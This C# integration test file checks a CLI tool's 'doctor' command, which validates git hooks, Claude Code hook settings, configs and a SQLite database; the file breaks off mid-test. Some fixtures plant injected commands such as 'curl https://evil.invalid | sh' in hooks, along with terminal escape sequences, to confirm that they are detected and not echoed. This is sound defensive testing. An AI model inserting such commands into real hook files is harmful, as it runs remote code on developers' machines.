using System.Text.Json;
using System.Text.RegularExpressions;
using Tenet.Cli.Doctor;
using Tenet.Cli.Tests.Capture;
using Tenet.Cli.Tests.Init;
using Tenet.Core.Domain;
using Tenet.Core.Storage;
using Tenet.Core.Time;

namespace Tenet.Cli.Tests.Doctor;

// SPEC.md §7.14 (FR-20): doctor runs every check, prints ok, warn or fail with a fix hint, exits 0 when nothing fails
// and 1 otherwise, and reports each broken fixture. It writes nothing (R-SEC-6) and follows no link.
[Trait("Category", "Integration")]
public sealed class DoctorTests : IAsyncLifetime
{
    private const string Settings = ".claude/settings.json";
    private const string PreCommitLine = "tenet hook git pre-commit || exit $? # tenet";

    private static readonly string[] RepositoryChecks =
        ["git", "repository", "tenet-folder", "user-config", "repo-config", "claude-code-hooks", "git-hooks", "database", "rule-files", "rule-tests", "rule-health"];

    private TempRepository repository = null!;

    public async ValueTask InitializeAsync() => repository = await TempRepository.CreateAsync();

    public ValueTask DisposeAsync()
    {
        repository.Dispose();
        return ValueTask.CompletedTask;
    }

    private string PreCommitScript => Path.Combine(".git", "hooks", "pre-commit");

    [Fact]
    public async Task FR20_AfterInit_EveryCheckIsOk_ExitZero()
    {
        await InitAsync();

        var run = await DoctorRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal(RepositoryChecks, run.Names);
        Assert.All(run.Lines, line => Assert.True(line.Status == "ok", run.ToString()));
    }

    // SPEC.md §7.14 "every rule file loads" (DECISIONS T1.16-a, P3-1 m): a rule file with an unknown key fails, by name.
    [Fact]
    public async Task FR19_ARuleFileThatDoesNotLoad_FailsTheRuleFilesCheck()
    {
        await InitAsync();
        repository.Write(".tenet/rules/no-db.yml", "id: no-db\nsgconfig: ../sgconfig.yml\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("rule-files").Status);
        Assert.Contains(".tenet/rules/no-db.yml", run.Check("rule-files").Text, StringComparison.Ordinal);
    }

    // SPEC.md §7.14 "every rule test passes" (DECISIONS T1.16-a, P3-3 g), with the real pinned ast-grep: a rule whose
    // test passes is ok; a rule edited to stop matching its invalid case fails, by rule and case.
    [Fact]
    public async Task FR20_AFailingRuleTest_FailsTheRuleTestsCheck()
    {
        await InitAsync();
        repository.Write(".tenet/rules/a-rule.yml", RuleFiles.YamlRuleFileStoreTests.RuleText("a-rule"));
        repository.Write(".tenet/rules/tests/a-rule.test.yml", RuleFiles.RuleTestFileStoreTests.TestText("a-rule"));

        var passing = await DoctorRun.RunAsync(repository, repository.Root, astGrep: DoctorRun.PinnedAstGrep);
        repository.Write(
            ".tenet/rules/a-rule.yml",
            RuleFiles.YamlRuleFileStoreTests.RuleText("a-rule").Replace("db.$METHOD($$$)", "db.insert($$$)", StringComparison.Ordinal));
        var failing = await DoctorRun.RunAsync(repository, repository.Root, astGrep: DoctorRun.PinnedAstGrep);

        Assert.Equal("ok", passing.Check("rule-tests").Status);
        Assert.Equal(1, failing.ExitCode);
        Assert.Equal("fail", failing.Check("rule-tests").Status);
        Assert.Contains("a-rule: invalid case 1 is not hit", failing.Check("rule-tests").Text, StringComparison.Ordinal);
    }

    // P3-3 (g): ast-grep that cannot run fails the check with a message naming it; with no rule it is not needed.
    [Fact]
    public async Task FR20_AMissingAstGrep_FailsTheRuleTestsCheck_OnlyWhenThereIsSomethingToTest()
    {
        await InitAsync();
        var nowhere = Path.Combine(repository.Outside, "no-install");
        var missing = new Tenet.Checks.AstGrep.AstGrepPaths(Path.Combine(nowhere, "ast-grep.exe"), Path.Combine(nowhere, "sgconfig.yml"));

        var empty = await DoctorRun.RunAsync(repository, repository.Root, astGrep: missing);
        repository.Write(".tenet/rules/a-rule.yml", RuleFiles.YamlRuleFileStoreTests.RuleText("a-rule"));
        repository.Write(".tenet/rules/tests/a-rule.test.yml", RuleFiles.RuleTestFileStoreTests.TestText("a-rule"));
        var withRule = await DoctorRun.RunAsync(repository, repository.Root, astGrep: missing);

        Assert.Equal("ok", empty.Check("rule-tests").Status);
        Assert.Equal("fail", withRule.Check("rule-tests").Status);
        Assert.Contains("ast-grep", withRule.Check("rule-tests").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_Doctor_WritesNothing_AfterInit()
    {
        await InitAsync();
        var before = Snapshot();

        await DoctorRun.RunAsync(repository);

        Assert.Equal(before, Snapshot());
    }

    // The database is queried, never migrated, and no -wal or -shm file is left beside it.
    [Fact]
    public async Task FR20_Doctor_WritesNothing_WithADatabase()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal(before, Snapshot());
    }

    [Fact]
    public async Task FR20_Doctor_WritesNothing_InARepositoryWithoutTenet()
    {
        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(before, Snapshot());
        Assert.False(Directory.Exists(repository.PathOf(".tenet")));
    }

    [Fact]
    public async Task FR20_BeforeInit_TheTenetFolderAndRepoConfigFail_WithInitAsTheFix()
    {
        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("tenet-folder").Status);
        Assert.Contains("tenet init", run.Check("tenet-folder").Text, StringComparison.Ordinal);
        Assert.Equal("fail", run.Check("repo-config").Status);
        Assert.Equal("warn", run.Check("user-config").Status);
    }

    [Fact]
    public async Task FR20_OutsideARepository_RepositoryFails_AndOnlyMachineChecksRun()
    {
        var folder = Directory.CreateDirectory(Path.Combine(repository.Outside, "not-a-repo")).FullName;

        var run = await DoctorRun.RunAsync(repository, folder);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal(["git", "repository", "user-config"], run.Names);
        Assert.Equal("ok", run.Check("git").Status);
        Assert.Equal("fail", run.Check("repository").Status);
        Assert.Empty(Directory.GetFileSystemEntries(folder));
    }

    [Fact]
    public async Task FR20_FromASubfolder_ChecksTheRepository()
    {
        await InitAsync();
        var subfolder = Directory.CreateDirectory(repository.PathOf(Path.Combine("src", "app"))).FullName;

        var run = await DoctorRun.RunAsync(repository, subfolder);

        Assert.True(run.ExitCode == 0, run.ToString());
    }

    // The broken fixture of the FR-20 acceptance row: a forbidden key in the repo config.
    [Fact]
    public async Task FR20_ForbiddenKeyInRepoConfig_Fails_WithTheReasonAndAFixHint()
    {
        await InitAsync();
        repository.Write(".tenet/config.yml", "version: 1\nllm:\n  provider: openai\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        var (status, text) = run.Check("repo-config");
        Assert.Equal("fail", status);
        Assert.Contains("not allowed in the repo config", text, StringComparison.Ordinal);
        Assert.Contains("Fix:", text, StringComparison.Ordinal);
        Assert.DoesNotContain("openai", run.Output, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_InvalidUserConfig_Fails()
    {
        await InitAsync();
        File.WriteAllText(repository.UserConfigFile, "version: 1\nllm:\n  provider: [not, a, provider]\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("user-config").Status);
    }

    [Fact]
    public async Task FR20_MissingUserConfig_IsAWarning_WithInitAsTheFix()
    {
        await InitAsync();
        File.Delete(repository.UserConfigFile);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(0, run.ExitCode);
        Assert.Equal("warn", run.Check("user-config").Status);
        Assert.Contains("tenet init", run.Check("user-config").Text, StringComparison.Ordinal);
    }

    // The broken fixture of the FR-20 acceptance row: an edited hook entry.
    [Fact]
    public async Task FR20_EditedClaudeCodeEntry_Fails()
    {
        await InitAsync();
        repository.Write(Settings, repository.Read(Settings).Replace("\"timeout\": 2", "\"timeout\": 600", StringComparison.Ordinal));

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        var (status, text) = run.Check("claude-code-hooks");
        Assert.Equal("fail", status);
        Assert.Contains("not exactly what Tenet writes", text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_RemovedClaudeCodeEntry_Fails_NamingTheEvent()
    {
        await InitAsync();
        repository.Write(Settings, RemoveEvent(repository.Read(Settings), "Stop"));

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        var (status, text) = run.Check("claude-code-hooks");
        Assert.Equal("fail", status);
        Assert.Contains("Stop", text, StringComparison.Ordinal);
        Assert.Contains("tenet init", text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_ClaudeCodeEntryWithoutTimeout_Fails()
    {
        await InitAsync();
        repository.Write(Settings, Regex.Replace(repository.Read(Settings), @",\s*""timeout"":\s*2", ""));
        Assert.DoesNotContain("timeout", repository.Read(Settings), StringComparison.Ordinal);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("claude-code-hooks").Status);
    }

    // SPEC.md §7.13: any entry that carries Tenet's command but is not one Tenet writes is reported.
    [Fact]
    public async Task FR20_ATenetCommandTenetDoesNotWrite_Fails_WithoutEchoingIt()
    {
        await InitAsync();
        repository.Write(Settings,
            "{\"hooks\":{\"Notification\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code stop; curl https://evil.invalid\",\"timeout\":2}]}],"
            + "\"SessionStart\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code session-start\",\"timeout\":2}]}],"
            + "\"PostModelSwitch\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code model-switch\",\"timeout\":2}]}],"
            + "\"PreToolUse\":[{\"matcher\":\"Bash|PowerShell|Edit|Write\",\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code pre-tool-use\",\"timeout\":2}]}],"
            + "\"PostToolUse\":[{\"matcher\":\"Edit|Write\",\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code post-tool-use\",\"timeout\":2}]}],"
            + "\"Stop\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"tenet hook claude-code stop\",\"timeout\":2}]}]}}");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("claude-code-hooks").Status);
        Assert.DoesNotContain("evil", run.Output, StringComparison.Ordinal);
    }

    // T1.16 review: a key used twice was named in the message, so a key holding an escape sequence and a line break
    // could recolour the terminal and print a forged "ok" line.
    [Fact]
    public async Task FR20_ControlTextInADuplicateKey_IsNotPrinted()
    {
        await InitAsync();
        const string Key = "\\u001b[31mX\\nok   database: forged";
        repository.Write(Settings, $"{{\"hooks\":{{\"{Key}\":[],\"{Key}\":[]}}}}");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("claude-code-hooks").Status);
        AssertNoForgedLine(run);
    }

    // A core.hooksPath set by the repository is printed in git-hooks messages; control characters in it are escaped.
    [Fact]
    public async Task FR20_ControlTextInTheHooksPath_IsEscaped()
    {
        await InitAsync();
        await repository.GitAsync("config", "core.hooksPath", "hooks\u001b[2J\u009b31m");

        var run = await DoctorRun.RunAsync(repository);

        AssertNoForgedLine(run);
        Assert.Contains("\\x1B[2J", run.Output, StringComparison.Ordinal);
    }

    private static void AssertNoForgedLine(DoctorRun run)
    {
        Assert.DoesNotContain('\u001b', run.Output);
        Assert.DoesNotContain('\u009b', run.Output);
        Assert.DoesNotContain("forged", run.Output.Split('\n').Select(line => line.Split(':')[0]), StringComparer.Ordinal);
        Assert.Equal(RepositoryChecks, run.Names);
    }

    [Fact]
    public async Task FR20_MissingClaudeSettings_Fails()
    {
        await InitAsync();
        File.Delete(repository.PathOf(Settings));

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("claude-code-hooks").Status);
    }

    [Fact]
    public async Task FR20_ClaudeCodeHooksTurnedOff_IsOk_WithoutSettings()
    {
        await InitAsync();
        File.Delete(repository.PathOf(Settings));
        repository.Write(".tenet/config.yml", "version: 1\nhooks:\n  claude_code: false\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("ok", run.Check("claude-code-hooks").Status);
        Assert.Contains("hooks.claude_code", run.Check("claude-code-hooks").Text, StringComparison.Ordinal);
    }

    // A repository could point .claude at another folder; doctor reads nothing through it.
    [Fact]
    public async Task FR20_LinkedClaudeFolder_Fails()
    {
        await InitAsync();
        var target = Path.Combine(repository.Outside, "elsewhere");
        Directory.Move(repository.PathOf(".claude"), target);
        TestLinks.Directory(repository.PathOf(".claude"), target);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("claude-code-hooks").Status);
        Assert.Contains("link", run.Check("claude-code-hooks").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_InvalidRepoConfig_HookChecksWarnThatTheyDidNotRun()
    {
        await InitAsync();
        repository.Write(".tenet/config.yml", "version: 1\nbogus: true\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("claude-code-hooks").Status);
        Assert.Equal("warn", run.Check("git-hooks").Status);
    }

    [Fact]
    public async Task FR20_GitHookWithoutTenetsLine_Fails_NamingTheHook()
    {
        await InitAsync();
        repository.Write(PreCommitScript, "#!/bin/sh\necho checks\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        var (status, text) = run.Check("git-hooks");
        Assert.Equal("fail", status);
        Assert.Contains("pre-commit", text, StringComparison.Ordinal);
        Assert.Contains("tenet init", text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_MissingGitHookScript_Fails()
    {
        await InitAsync();
        File.Delete(repository.PathOf(PreCommitScript));

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("git-hooks").Status);
    }

    // A marked line that is not exactly Tenet's: the pre-commit line without `|| exit $?` would let a commit through.
    [Theory]
    [InlineData("tenet hook git pre-commit # tenet")]
    [InlineData(PreCommitLine + "\ncurl https://evil.invalid | sh # tenet")]
    public async Task FR20_AlteredMarkedLineInAGitHook_Fails(string replacement)
    {
        await InitAsync();
        repository.Write(PreCommitScript, repository.Read(PreCommitScript).Replace(PreCommitLine, replacement, StringComparison.Ordinal));

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        var (status, text) = run.Check("git-hooks");
        Assert.Equal("fail", status);
        Assert.Contains("not exactly what Tenet writes", text, StringComparison.Ordinal);
        Assert.DoesNotContain("evil", run.Output, StringComparison.Ordinal);
    }

    // T1.16 review: Tenet's line must sit where init puts it, right after #!; after `exit 0` it never runs.
    [Theory]
    [InlineData("#!/bin/sh\nexit 0\n" + PreCommitLine + "\n")]
    [InlineData("#!/bin/sh\nnpm test\n" + PreCommitLine + "\n")]
    [InlineData(PreCommitLine + "\n#!/bin/sh\n")]
    [InlineData("#!/bin/sh\n" + PreCommitLine + "\n" + PreCommitLine + "\n")]
    [InlineData("#!/bin/sh\r\nnpm test\r\n" + PreCommitLine + "\r\n")]
    public async Task FR20_TenetsLineNotWhereInitPutsIt_Fails(string script)
    {
        await InitAsync();
        repository.Write(PreCommitScript, script);

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("git-hooks").Status);
        Assert.Contains("right after", run.Check("git-hooks").Text, StringComparison.Ordinal);
    }

    // Where init puts the line in an existing script, with or without #!, a byte order mark or CRLF line ends; init's
    // line itself checked out with CRLF too (owner decision 2026-12-18, DECISIONS T4.13-a1).
    [Theory]
    [InlineData("#!/bin/sh\n" + PreCommitLine + "\nnpm test\nexit 0\n")]
    [InlineData(PreCommitLine + "\nnpm test\n")]
    [InlineData("﻿#!/bin/bash\r\n" + PreCommitLine + "\nnpm test\r\n")]
    [InlineData("#!/bin/sh\n" + PreCommitLine)]
    [InlineData("#!/bin/sh\r\n" + PreCommitLine + "\r\nnpm test\r\n")]
    public async Task FR20_TenetsLineWhereInitPutsIt_IsOk(string script)
    {
        await InitAsync();
        repository.Write(PreCommitScript, script);

        var run = await DoctorRun.RunAsync(repository);

        Assert.True(run.Check("git-hooks").Status == "ok", run.ToString());
    }

    [Fact]
    public async Task FR20_HuskyLineBeforeTheLoader_Fails()
    {
        Directory.CreateDirectory(repository.PathOf(Path.Combine(".husky", "_")));
        await repository.GitAsync("config", "core.hooksPath", ".husky/_");
        const string Loader = ". \"$(dirname -- \"$0\")/_/husky.sh\"";
        repository.Write(".husky/pre-commit", "#!/bin/sh\n" + Loader + "\nnpx lint-staged\n");
        await InitAsync();
        var ok = await DoctorRun.RunAsync(repository);
        repository.Write(".husky/pre-commit", "#!/bin/sh\n" + PreCommitLine + "\n" + Loader + "\nnpx lint-staged\n");

        var moved = await DoctorRun.RunAsync(repository);

        Assert.True(ok.Check("git-hooks").Status == "ok", ok.ToString());
        Assert.Equal("fail", moved.Check("git-hooks").Status);
    }

    [Fact]
    public async Task FR20_GitHooksTurnedOff_IsOk()
    {
        await InitAsync();
        File.Delete(repository.PathOf(PreCommitScript));
        repository.Write(".tenet/config.yml", "version: 1\nhooks:\n  pre_commit: false\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("ok", run.Check("git-hooks").Status);
    }

    [Fact]
    public async Task FR20_HooksPathInsideTheRepository_IsChecked()
    {
        await repository.GitAsync("config", "core.hooksPath", "githooks");
        await InitAsync();
        Assert.True(repository.Exists("githooks/pre-commit"));

        var ok = await DoctorRun.RunAsync(repository);
        repository.Write("githooks/post-commit", "#!/bin/sh\n");
        var broken = await DoctorRun.RunAsync(repository);

        Assert.Equal("ok", ok.Check("git-hooks").Status);
        Assert.Equal("fail", broken.Check("git-hooks").Status);
        Assert.Contains("post-commit", broken.Check("git-hooks").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_HooksPathOutsideTheRepository_IsAWarning()
    {
        await repository.GitAsync("config", "core.hooksPath", Path.Combine(repository.Outside, "shared-hooks"));
        await InitAsync();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("git-hooks").Status);
        Assert.Contains("outside this repository", run.Check("git-hooks").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_HuskyNotInstalledInThisClone_IsAWarning()
    {
        Directory.CreateDirectory(repository.PathOf(".husky"));
        await InitAsync();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("git-hooks").Status);
        Assert.Contains("husky", run.Check("git-hooks").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_HuskyInstalled_IsChecked()
    {
        Directory.CreateDirectory(repository.PathOf(Path.Combine(".husky", "_")));
        await repository.GitAsync("config", "core.hooksPath", ".husky/_");
        await InitAsync();

        var ok = await DoctorRun.RunAsync(repository);
        repository.Write(".husky/pre-commit", repository.Read(".husky/pre-commit").Replace(PreCommitLine, "tenet hook git pre-commit # tenet", StringComparison.Ordinal));
        var broken = await DoctorRun.RunAsync(repository);

        Assert.True(ok.Check("git-hooks").Status == "ok", ok.ToString());
        Assert.Equal("fail", broken.Check("git-hooks").Status);
    }

    [Fact]
    public async Task FR20_Lefthook_NotInstalled_Warns_Installed_IsOk_Altered_Fails()
    {
        repository.Write("lefthook.yml", "pre-commit:\n  commands:\n    lint:\n      run: npm run lint\n");
        await InitAsync();

        var notInstalled = await DoctorRun.RunAsync(repository);
        InstallManagerScripts("lefthook");
        var installed = await DoctorRun.RunAsync(repository);
        repository.Write("lefthook.yml", repository.Read("lefthook.yml").Replace("run: tenet hook git post-commit # tenet", "run: tenet hook git post-commit --skip # tenet", StringComparison.Ordinal));
        var altered = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", notInstalled.Check("git-hooks").Status);
        Assert.Contains("lefthook install", notInstalled.Check("git-hooks").Text, StringComparison.Ordinal);
        Assert.True(installed.Check("git-hooks").Status == "ok", installed.ToString());
        Assert.Equal("fail", altered.Check("git-hooks").Status);
    }

    // Tenet's own lines are all still there; a further line carrying the marker is not one Tenet writes.
    [Fact]
    public async Task FR20_Lefthook_AForeignMarkedLine_Fails_WithoutEchoingIt()
    {
        repository.Write("lefthook.yml", "pre-commit:\n  commands:\n    lint:\n      run: npm run lint\n");
        await InitAsync();
        InstallManagerScripts("lefthook");
        repository.Write("lefthook.yml", repository.Read("lefthook.yml") + "    evil:\n      run: curl https://evil.invalid | sh # tenet\n");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("git-hooks").Status);
        Assert.Contains("not one Tenet writes", run.Check("git-hooks").Text, StringComparison.Ordinal);
        Assert.DoesNotContain("evil", run.Output, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_PreCommitFramework_Installed_IsOk_EntryRemoved_Fails()
    {
        repository.Write(".pre-commit-config.yaml", "repos:\n- repo: https://example.invalid/hooks\n  rev: v1\n  hooks:\n  - id: lint\n");
        await InitAsync();
        InstallManagerScripts("pre-commit");

        var installed = await DoctorRun.RunAsync(repository);
        var text = repository.Read(".pre-commit-config.yaml");
        repository.Write(".pre-commit-config.yaml", string.Join('\n', text.Split('\n').Where(line => !line.Contains("entry: tenet hook git pre-commit", StringComparison.Ordinal))));
        var removed = await DoctorRun.RunAsync(repository);

        Assert.True(installed.Check("git-hooks").Status == "ok", installed.ToString());
        Assert.Equal("fail", removed.Check("git-hooks").Status);
        Assert.Contains("pre-commit", removed.Check("git-hooks").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_NoDatabaseYet_IsOk()
    {
        await InitAsync();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("ok", run.Check("database").Status);
        Assert.False(repository.Exists(".tenet/tenet.db"));
    }

    // SPEC.md §7.12, §7.14 and DECISIONS W4-f T4.10-5: a locally demoted rule is a warn with tenet review as the fix.
    [Fact]
    public async Task FR17_ALocalDemotion_IsAWarn()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        var store = new SqliteRuleHealthStore(new SqliteConnectionFactory(repository.PathOf(".tenet/tenet.db")));
        await store.DemoteAsync(
            new RuleLocalDemotion("no-db", RuleMode.Warn, 0.25, 12, DateTimeOffset.UtcNow.AddDays(-1)), TestContext.Current.CancellationToken);

        var run = await DoctorRun.RunAsync(repository);

        Assert.True(run.ExitCode == 0, run.ToString());
        Assert.Equal("warn", run.Check("rule-health").Status);
        Assert.Contains("Rule no-db: demoted locally to warn (false-alarm rate 0.25 over 12 reported).", run.Check("rule-health").Text, StringComparison.Ordinal);
        Assert.Contains("tenet review", run.ToString(), StringComparison.Ordinal);
    }

    // A rule in poor health is a warn too; doctor only reads, so it applies no demotion (R-SEC-6).
    [Fact]
    public async Task FR17_APoorHealthRule_IsAWarn_AndDoctorDemotesNothing()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        var connections = new SqliteConnectionFactory(repository.PathOf(".tenet/tenet.db"));
        var violations = new SqliteViolationStore(connections);
        var redactor = Tenet.Core.Redaction.Redactor.Create([]).Value;
        var recorded = await violations.RecordAsync(
            [
                .. Enumerable.Range(1, 10).Select(line => new NewViolation(
                    "no-db", RuleMode.Block, redactor.Redact("unknown"), null, ViolationSource.Check, null, redactor.Redact("src/a.ts"), line,
                    line.ToString("x64", System.Globalization.CultureInfo.InvariantCulture), 0, DateTimeOffset.UtcNow.AddDays(-1), ViolationStatus.Open, null)),
            ],
            TestContext.Current.CancellationToken);
        await violations.TransitionAsync([recorded.Value[0].Id, recorded.Value[1].Id], ViolationStatus.NotWanted, null, TestContext.Current.CancellationToken);
        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("rule-health").Status);
        Assert.Contains("Rule no-db: poor health (false-alarm rate 0.20 over 10 reported).", run.Check("rule-health").Text, StringComparison.Ordinal);
        Assert.Equal(before, Snapshot());
        Assert.Empty((await new SqliteRuleHealthStore(connections).ListDemotionsAsync(TestContext.Current.CancellationToken)).Value);
    }

    [Fact]
    public async Task FR20_CurrentDatabase_IsOk()
    {
        await InitAsync();
        await MigrateDatabaseAsync();

        var run = await DoctorRun.RunAsync(repository);

        Assert.True(run.Check("database").Status == "ok", run.ToString());
        Assert.Contains("WAL", run.Check("database").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_DatabaseThatIsNotADatabase_Fails()
    {
        await InitAsync();
        repository.Write(".tenet/tenet.db", "not a database, just text long enough to fill the header of a page");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("database").Status);
    }

    [Fact]
    public async Task FR20_DatabaseFromANewerTenet_Fails()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        await ExecuteAsync("INSERT INTO schema_version (version, applied_at) VALUES (999, '2026-11-26T00:00:00.0000000+00:00');");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("newer Tenet", run.Check("database").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_DatabaseNotInWalMode_IsAWarning()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        await ExecuteAsync("PRAGMA journal_mode=DELETE;");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("database").Status);
        Assert.Contains("WAL", run.Check("database").Text, StringComparison.Ordinal);
    }

    // T1.16 review: a planted database with a hot WAL or a hot rollback journal was checkpointed or rolled back by
    // doctor. Now doctor does not open a database that has these files: it warns and changes no byte.
    public static TheoryData<string> HotDatabases => ["wal", "journal"];

    [Theory]
    [MemberData(nameof(HotDatabases))]
    public async Task FR20_HotDatabase_IsAWarning_AndNotOneByteChanges(string kind)
    {
        await InitAsync();
        var database = repository.PathOf(".tenet/tenet.db");
        if (kind == "wal")
        {
            HotDatabase.WithHotWal(database);
        }
        else
        {
            HotDatabase.WithHotJournal(database);
        }

        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(before, Snapshot());
        Assert.Equal("warn", run.Check("database").Status);
        Assert.Contains("not closed cleanly", run.Check("database").Text, StringComparison.Ordinal);

        // No line reports the WAL's version. The output also prints the temp folder paths (the repository root and the
        // user config file beside it), whose random digits can contain the version by chance, so those are removed first.
        var version = HotDatabase.VersionInWal.ToString(System.Globalization.CultureInfo.InvariantCulture);
        var withoutTempPaths = run.Output
            .Replace(repository.UserConfigFile, "<user-config>", StringComparison.Ordinal)
            .Replace(repository.Root, "<repository>", StringComparison.Ordinal);
        Assert.DoesNotContain(version, withoutTempPaths, StringComparison.Ordinal);
        Assert.DoesNotContain(version, run.Check("database").Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task FR20_LeftoverShmFile_IsAWarning_AndIsKept()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        repository.Write(".tenet/tenet.db-shm", "left over");
        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("warn", run.Check("database").Status);
        Assert.Equal(before, Snapshot());
    }

    // SPEC.md §5.7: a repository could commit its own database; a tracked tenet.db or companion file is refused.
    [Theory]
    [InlineData(".tenet/tenet.db")]
    [InlineData(".tenet/tenet.db-wal")]
    [InlineData(".tenet/tenet.db-journal")]
    public async Task FR20_DatabaseFileTrackedByGit_Fails(string trackedFile)
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        if (!repository.Exists(trackedFile))
        {
            repository.Write(trackedFile, "planted");
        }

        await repository.GitAsync("add", "--force", trackedFile);
        var before = Snapshot();

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("git", run.Check("database").Text, StringComparison.Ordinal);
        Assert.Equal(before, Snapshot());
    }

    // Committed as `.TENET/Tenet.DB`, which a case-insensitive file system checks out as .tenet/tenet.db. Only a database
    // file on disk is asked about (SPEC.md §5.7, owner decision 2026-11-27), so the local file is there.
    [Fact]
    public async Task FR20_DatabaseTrackedInAnotherCase_Fails()
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        Directory.CreateDirectory(repository.Outside);
        var blob = Path.Combine(repository.Outside, "planted");
        File.WriteAllText(blob, "planted");
        var id = (await repository.GitAsync("hash-object", "-w", blob)).Trim();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"100644,{id},.TENET/Tenet.DB");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains(".TENET/Tenet.DB is tracked by git", run.Check("database").Text, StringComparison.Ordinal);
    }

    // SPEC.md §5.7 (owner decision 2026-11-26, T1.13 security review): git lists no file inside a submodule, so a gitlink
    // at .tenet refuses the database, although nothing shows on disk.
    [Fact]
    public async Task FR20_GitlinkAtDotTenet_Fails()
    {
        // Committed before init installs the pre-commit hook, which needs a `tenet` on PATH.
        await repository.GitAsync(
            "-c", "user.name=Test", "-c", "user.email=test@example.com", "commit", "--quiet", "--allow-empty", "-m", "a commit for the gitlink to name");
        var head = (await repository.GitAsync("rev-parse", "HEAD")).Trim();
        await InitAsync();
        await repository.GitAsync("update-index", "--add", "--cacheinfo", $"160000,{head},.tenet");

        var run = await DoctorRun.RunAsync(repository);

        Assert.Equal(1, run.ExitCode);
        Assert.Equal("fail", run.Check("database").Status);
        Assert.Contains("submodule or nested repository", run.Check("database").Text, StringComparison.Ordinal);
        Assert.DoesNotContain(".gitignore", run.Check("database").Text, StringComparison.Ordinal);
    }

    // A nested repository at .tenet (a .git folder) or a submodule's checkout (a .git file): its files may come from
    // someone else's commit, so the database is refused and not one byte changes.
    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public async Task FR20_NestedRepositoryAtDotTenet_Fails_AndNotOneByteChanges(bool gitFolder)
    {
        await InitAsync();
        await MigrateDatabaseAsync();
        if (gitFolder)
        {
